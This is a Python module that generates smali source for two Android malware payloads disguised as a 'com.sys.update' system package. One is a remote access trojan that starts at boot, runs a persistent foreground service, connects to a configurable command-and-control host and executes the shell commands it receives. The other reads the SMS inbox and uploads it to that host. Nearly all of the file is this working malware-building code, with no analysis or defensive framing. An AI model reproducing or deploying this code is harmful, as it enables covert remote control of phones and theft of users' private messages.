BOOT_RECEIVER = r"""
.class public Lcom/sys/update/BootReceiver;
.super Landroid/content/BroadcastReceiver;
.source "BootReceiver.java"

.method public constructor <init>()V
    .locals 0
    invoke-direct {p0}, Landroid/content/BroadcastReceiver;-><init>()V
    return-void
.end method

.method public onReceive(Landroid/content/Context;Landroid/content/Intent;)V
    .locals 2
    new-instance v0, Landroid/content/Intent;
    const-class v1, Lcom/sys/update/__SERVICE__;
    invoke-direct {v0, p1, v1}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V
    invoke-virtual {p1, v0}, Landroid/content/Context;->startForegroundService(Landroid/content/Intent;)Landroid/content/ComponentName;
    return-void
.end method
"""

SERVICE = r"""
.class public Lcom/sys/update/__SERVICE__;
.super Landroid/app/Service;
.source "__SERVICE__.java"

.method public constructor <init>()V
    .locals 0
    invoke-direct {p0}, Landroid/app/Service;-><init>()V
    return-void
.end method

.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .locals 1
    const/4 v0, 0x0
    return-object v0
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .locals 5
    invoke-super {p0, p1, p2, p3}, Landroid/app/Service;->onStartCommand(Landroid/content/Intent;II)I
    new-instance v0, Landroid/app/NotificationChannel;
    const-string v1, "svc"
    const-string v2, "svc"
    const/4 v3, 0x1
    invoke-direct {v0, v1, v2, v3}, Landroid/app/NotificationChannel;-><init>(Ljava/lang/String;Ljava/lang/CharSequence;I)V
    const-string v1, "notification"
    invoke-virtual {p0, v1}, Landroid/app/Service;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Landroid/app/NotificationManager;
    invoke-virtual {v1, v0}, Landroid/app/NotificationManager;->createNotificationChannel(Landroid/app/NotificationChannel;)V
    new-instance v0, Landroid/app/Notification$Builder;
    const-string v1, "svc"
    invoke-direct {v0, p0, v1}, Landroid/app/Notification$Builder;-><init>(Landroid/content/Context;Ljava/lang/String;)V
    const-string v1, "sys"
    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setContentTitle(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;
    const-string v1, "run"
    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setContentText(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;
    invoke-virtual {v0}, Landroid/app/Notification$Builder;->build()Landroid/app/Notification;
    move-result-object v0
    const/4 v1, 0x1
    invoke-virtual {p0, v1, v0}, Landroid/app/Service;->startForeground(ILandroid/app/Notification;)V
    new-instance v0, Ljava/lang/Thread;
    new-instance v1, Lcom/sys/update/__THREAD__;
    invoke-direct {v1, p0}, Lcom/sys/update/__THREAD__;-><init>(Lcom/sys/update/__SERVICE__;)V
    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V
    const/4 v0, 0x1
    return v0
.end method
"""

EXEC_METHOD = r"""
.method private exec(Ljava/lang/String;)Ljava/lang/String;
    .locals 6
    const-string v0, "ERR"
    :try_start_0
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;
    move-result-object v1
    invoke-virtual {v1, p1}, Ljava/lang/Runtime;->exec(Ljava/lang/String;)Ljava/lang/Process;
    move-result-object v1
    invoke-virtual {v1}, Ljava/lang/Process;->getInputStream()Ljava/io/InputStream;
    move-result-object v2
    new-instance v3, Ljava/util/Scanner;
    invoke-direct {v3, v2}, Ljava/util/Scanner;-><init>(Ljava/io/InputStream;)V
    const-string v4, "\\A"
    invoke-virtual {v3, v4}, Ljava/util/Scanner;->useDelimiter(Ljava/lang/String;)Ljava/util/Scanner;
    invoke-virtual {v3}, Ljava/util/Scanner;->hasNext()Z
    move-result v5
    if-eqz v5, :cond_0
    invoke-virtual {v3}, Ljava/util/Scanner;->next()Ljava/lang/String;
    move-result-object v0
    :cond_0
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0
    return-object v0
    :catch_0
    move-exception v1
    return-object v0
.end method
"""

RAT_THREAD = r"""
.class public Lcom/sys/update/RatThread;
.super Ljava/lang/Object;
.implements Ljava/lang/Runnable;
.source "RatThread.java"

.field private svc:Lcom/sys/update/RatService;

.method public constructor <init>(Lcom/sys/update/RatService;)V
    .locals 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput-object p1, p0, Lcom/sys/update/RatThread;->svc:Lcom/sys/update/RatService;
    return-void
.end method

.method public run()V
    .locals 9
    :try_start_0
    new-instance v0, Ljava/net/Socket;
    invoke-direct {v0}, Ljava/net/Socket;-><init>()V
    new-instance v1, Ljava/net/InetSocketAddress;
    const-string v2, "__C2_HOST__"
    const/16 v3, __C2_PORT__
    invoke-direct {v1, v2, v3}, Ljava/net/InetSocketAddress;-><init>(Ljava/lang/String;I)V
    const/16 v4, 0x2710
    invoke-virtual {v0, v1, v4}, Ljava/net/Socket;->connect(Ljava/net/SocketAddress;I)V
    invoke-virtual {v0}, Ljava/net/Socket;->getInputStream()Ljava/io/InputStream;
    move-result-object v1
    invoke-virtual {v0}, Ljava/net/Socket;->getOutputStream()Ljava/io/OutputStream;
    move-result-object v2
    new-instance v3, Ljava/io/BufferedReader;
    new-instance v4, Ljava/io/InputStreamReader;
    invoke-direct {v4, v1}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;)V
    invoke-direct {v3, v4}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V
    :goto_0
    invoke-virtual {v3}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;
    move-result-object v4
    if-nez v4, :cond_0
    goto :goto_1
    :cond_0
    invoke-direct {p0, v4}, Lcom/sys/update/RatThread;->exec(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v5}, Ljava/lang/String;->getBytes()[B
    move-result-object v5
    invoke-virtual {v2, v5}, Ljava/io/OutputStream;->write([B)V
    const/16 v5, 0xA
    invoke-virtual {v2, v5}, Ljava/io/OutputStream;->write(I)V
    invoke-virtual {v2}, Ljava/io/OutputStream;->flush()V
    goto :goto_0
    :goto_1
    invoke-virtual {v0}, Ljava/net/Socket;->close()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0
    goto :goto_2
    :catch_0
    move-exception v0
    :goto_2
    return-void
.end method
""" + EXEC_METHOD

STEALER_THREAD = r"""
.class public Lcom/sys/update/StealerThread;
.super Ljava/lang/Object;
.implements Ljava/lang/Runnable;
.source "StealerThread.java"

.field private svc:Lcom/sys/update/StealerService;

.method public constructor <init>(Lcom/sys/update/StealerService;)V
    .locals 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput-object p1, p0, Lcom/sys/update/StealerThread;->svc:Lcom/sys/update/StealerService;
    return-void
.end method

.method public run()V
    .locals 6
    :try_start_0
    const-string v0, "content query --uri content://sms/inbox"
    invoke-direct {p0, v0}, Lcom/sys/update/StealerThread;->exec(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v1
    new-instance v2, Ljava/net/Socket;
    invoke-direct {v2}, Ljava/net/Socket;-><init>()V
    new-instance v3, Ljava/net/InetSocketAddress;
    const-string v4, "__C2_HOST__"
    const/16 v5, __C2_PORT__
    invoke-direct {v3, v4, v5}, Ljava/net/InetSocketAddress;-><init>(Ljava/lang/String;I)V
    const/16 v4, 0x2710
    invoke-virtual {v2, v3, v4}, Ljava/net/Socket;->connect(Ljava/net/SocketAddress;I)V
    invoke-virtual {v2}, Ljava/net/Socket;->getOutputStream()Ljava/io/OutputStream;
    move-result-object v3
    invoke-virtual {v1}, Ljava/lang/String;->getBytes()[B
    move-result-object v1
    new-instance v4, Ljava/lang/StringBuilder;
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V
    const-string v5, "POST /upload HTTP/1.1\r\nHost: c2\r\nContent-Length: "
    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    array-length v5, v1
    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v5, "\r\n\r\n"
    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v4
    invoke-virtual {v4}, Ljava/lang/String;->getBytes()[B
    move-result-object v4
    invoke-virtual {v3, v4}, Ljava/io/OutputStream;->write([B)V
    invoke-virtual {v3, v1}, Ljava/io/OutputStream;->write([B)V
    invoke-virtual {v3}, Ljava/io/OutputStream;->flush()V
    invoke-virtual {v2}, Ljava/net/Socket;->close()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0
    goto :goto_0
    :catch_0
    move-exception v2
    :goto_0
    return-void
.end method
""" + EXEC_METHOD


def _render(tpl, **kw):
    for k, v in kw.items():
        tpl = tpl.replace(f"__{k}__", str(v))
    return tpl


def rat_files(c2_host, c2_port):
    port_hex = hex(c2_port)
    return {
        "smali/com/sys/update/BootReceiver.smali": _render(BOOT_RECEIVER, SERVICE="RatService"),
        "smali/com/sys/update/RatService.smali": _render(SERVICE, SERVICE="RatService", THREAD="RatThread"),
        "smali/com/sys/update/RatThread.smali": _render(RAT_THREAD, C2_HOST=c2_host, C2_PORT=port_hex),
    }


def stealer_files(c2_host, c2_port):
    port_hex = hex(c2_port)
    return {
        "smali/com/sys/update/BootReceiver.smali": _render(BOOT_RECEIVER, SERVICE="StealerService"),
        "smali/com/sys/update/StealerService.smali": _render(SERVICE, SERVICE="StealerService", THREAD="StealerThread"),
        "smali/com/sys/update/StealerThread.smali": _render(STEALER_THREAD, C2_HOST=c2_host, C2_PORT=port_hex),
    }